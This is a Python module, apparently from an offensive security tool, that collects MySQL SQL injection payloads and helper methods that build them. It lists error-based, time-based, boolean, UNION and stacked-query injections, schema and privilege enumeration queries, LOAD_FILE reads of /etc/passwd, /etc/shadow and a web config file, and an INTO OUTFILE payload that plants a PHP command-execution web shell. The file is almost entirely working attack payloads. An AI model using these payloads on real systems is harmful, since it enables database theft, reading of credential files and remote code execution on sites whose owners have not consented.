"""MySQL-specific SQL injection payloads."""

from typing import List, Dict


class MySQLPayloads:
    """MySQL-specific SQL injection payloads and techniques."""

    # MySQL-specific error-based payloads
    ERROR_BASED = [
        # EXTRACTVALUE
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user()),0x7e))-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -",

        # UPDATEXML
        "' AND UPDATEXML(1,CONCAT(0x7e,version(),0x7e),1)-- -",
        "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user()),0x7e),1)-- -",
        "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT database()),0x7e),1)-- -",

        # Double Query (floor)
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT user()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",

        # EXP overflow (MySQL 5.5.5+)
        "' AND EXP(~(SELECT * FROM (SELECT version())a))-- -",
        "' AND EXP(~(SELECT * FROM (SELECT user())a))-- -",

        # BIGINT overflow
        "' AND (SELECT 1 FROM (SELECT ~0^(SELECT version()))x)-- -",

        # JSON functions (MySQL 5.7+)
        "' AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(version())) USING utf8)))-- -",

        # GeometryCollection (MySQL)
        "' AND GeometryCollection((SELECT * FROM (SELECT * FROM (SELECT version())a)b))-- -",
    ]

    # MySQL time-based payloads
    TIME_BASED = [
        "' AND SLEEP(5)-- -",
        '" AND SLEEP(5)-- -',
        " AND SLEEP(5)-- -",
        "') AND SLEEP(5)-- -",
        "')) AND SLEEP(5)-- -",
        "' OR SLEEP(5)-- -",
        "' AND (SELECT SLEEP(5))-- -",
        "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -",
        "' AND BENCHMARK(10000000,SHA1('test'))-- -",
        "' AND BENCHMARK(5000000,MD5('test'))-- -",
        "';SELECT SLEEP(5)-- -",
        "';(SELECT SLEEP(5))-- -",

        # Conditional time-based
        "' AND IF(1=1,SLEEP(5),0)-- -",
        "' AND IF(1=2,SLEEP(0),SLEEP(5))-- -",
        "' AND (SELECT IF(1=1,SLEEP(5),0))-- -",
    ]

    # MySQL boolean-based payloads
    BOOLEAN_BASED = [
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": "' AND 'a'='a'-- -", "false": "' AND 'a'='b'-- -"},
        {"true": "' AND CONNECTION_ID()=CONNECTION_ID()-- -", "false": "' AND CONNECTION_ID()=0-- -"},
        {"true": "' AND MID('a',1,1)='a'-- -", "false": "' AND MID('a',1,1)='b'-- -"},
        {"true": "' AND ORD('a')=97-- -", "false": "' AND ORD('a')=98-- -"},
        {"true": "' AND ISNULL(NULL)-- -", "false": "' AND ISNULL(1)-- -"},
    ]

    # MySQL information extraction queries
    INFO_QUERIES = {
        'version': "SELECT VERSION()",
        'version_alt': "SELECT @@version",
        'version_comment': "SELECT @@version_comment",
        'user': "SELECT USER()",
        'current_user': "SELECT CURRENT_USER()",
        'system_user': "SELECT SYSTEM_USER()",
        'database': "SELECT DATABASE()",
        'hostname': "SELECT @@hostname",
        'datadir': "SELECT @@datadir",
        'basedir': "SELECT @@basedir",
    }

    # MySQL schema enumeration queries
    SCHEMA_QUERIES = {
        'databases': "SELECT schema_name FROM information_schema.schemata",
        'tables': "SELECT table_name FROM information_schema.tables WHERE table_schema=database()",
        'tables_in_db': "SELECT table_name FROM information_schema.tables WHERE table_schema='{db}'",
        'columns': "SELECT column_name FROM information_schema.columns WHERE table_name='{table}'",
        'columns_in_db': "SELECT column_name FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{table}'",
    }

    # MySQL privilege enumeration
    PRIVILEGE_QUERIES = {
        'file_priv': "SELECT file_priv FROM mysql.user WHERE user=SUBSTRING_INDEX(USER(),'@',1)",
        'super_priv': "SELECT super_priv FROM mysql.user WHERE user=SUBSTRING_INDEX(USER(),'@',1)",
        'all_privs': "SELECT * FROM mysql.user WHERE user=SUBSTRING_INDEX(USER(),'@',1)",
    }

    # MySQL file operations
    FILE_PAYLOADS = [
        # Read file (requires FILE privilege)
        "' UNION SELECT LOAD_FILE('/etc/passwd')-- -",
        "' UNION SELECT LOAD_FILE('/etc/shadow')-- -",
        "' UNION SELECT LOAD_FILE('/var/www/html/config.php')-- -",
        "' UNION SELECT LOAD_FILE('C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts')-- -",

        # Write file (requires FILE privilege and secure_file_priv='')
        "' UNION SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -",
        "' UNION SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO DUMPFILE '/var/www/html/shell.php'-- -",
    ]

    # MySQL stacked queries
    STACKED_QUERIES = [
        "'; SELECT SLEEP(5)-- -",
        "'; SELECT 1-- -",
        "'; INSERT INTO users VALUES('hacked','hacked')-- -",
    ]

    # MySQL comment variations
    COMMENTS = [
        "-- -",
        "--",
        "#",
        "/**/",
        "/*!*/",
        "/*!50000*/",
        "-- \t",
        "-- \n",
        ";%00",
    ]

    # MySQL specific functions for data extraction
    EXTRACTION_FUNCTIONS = {
        'substring': "SUBSTRING(({query}),{pos},{len})",
        'mid': "MID(({query}),{pos},{len})",
        'left': "LEFT(({query}),{len})",
        'right': "RIGHT(({query}),{len})",
        'ascii': "ASCII(SUBSTRING(({query}),{pos},1))",
        'ord': "ORD(SUBSTRING(({query}),{pos},1))",
        'length': "LENGTH(({query}))",
        'char_length': "CHAR_LENGTH(({query}))",
    }

    @classmethod
    def get_error_payload(cls, query: str, technique: str = 'extractvalue') -> str:
        """Build error-based extraction payload."""
        templates = {
            'extractvalue': f"' AND EXTRACTVALUE(1,CONCAT(0x7e,({query}),0x7e))-- -",
            'updatexml': f"' AND UPDATEXML(1,CONCAT(0x7e,({query}),0x7e),1)-- -",
            'floor': f"' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(({query}),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            'exp': f"' AND EXP(~(SELECT * FROM (SELECT ({query}))a))-- -",
        }
        return templates.get(technique, templates['extractvalue'])

    @classmethod
    def get_time_payload(cls, condition: str, delay: int = 5) -> str:
        """Build conditional time-based payload."""
        return f"' AND IF({condition},SLEEP({delay}),0)-- -"

    @classmethod
    def get_union_payload(cls, columns: int, position: int, query: str) -> str:
        """Build UNION-based extraction payload."""
        cols = ['NULL'] * columns
        cols[position] = f"({query})"
        return f"' UNION SELECT {','.join(cols)}-- -"

    @classmethod
    def get_blind_extraction_payload(cls, query: str, position: int, char: str) -> str:
        """Build boolean blind extraction payload."""
        return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"

    @classmethod
    def get_tables_query(cls, database: str = None) -> str:
        """Get query to list tables."""
        if database:
            return f"SELECT table_name FROM information_schema.tables WHERE table_schema='{database}'"
        return "SELECT table_name FROM information_schema.tables WHERE table_schema=database()"

    @classmethod
    def get_columns_query(cls, table: str, database: str = None) -> str:
        """Get query to list columns."""
        if database:
            return f"SELECT column_name FROM information_schema.columns WHERE table_schema='{database}' AND table_name='{table}'"
        return f"SELECT column_name FROM information_schema.columns WHERE table_name='{table}'"
